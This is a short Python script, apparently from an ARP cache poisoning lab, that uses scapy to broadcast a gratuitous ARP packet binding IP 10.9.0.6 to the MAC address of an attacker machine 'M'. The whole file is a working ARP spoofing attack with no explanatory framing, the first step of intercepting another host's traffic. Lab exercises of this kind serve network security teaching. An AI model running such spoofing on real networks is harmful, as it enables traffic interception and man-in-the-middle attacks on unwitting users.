#!/usr/bin/env python3
from scapy.all import *

# MAC address and network interface of machine M
mac_addr = "02:42:0a:09:00:69"
iface = "eth0"

# Constructing the ARP gratuitous packet
E = Ether(dst="ff:ff:ff:ff:ff:ff")  # Broadcast
A = ARP(op=1, psrc="10.9.0.6", pdst="10.9.0.6", hwsrc=mac_addr, hwdst="ff:ff:ff:ff:ff:ff")
pkt = E/A

# Sending the packet
sendp(pkt, iface=iface)
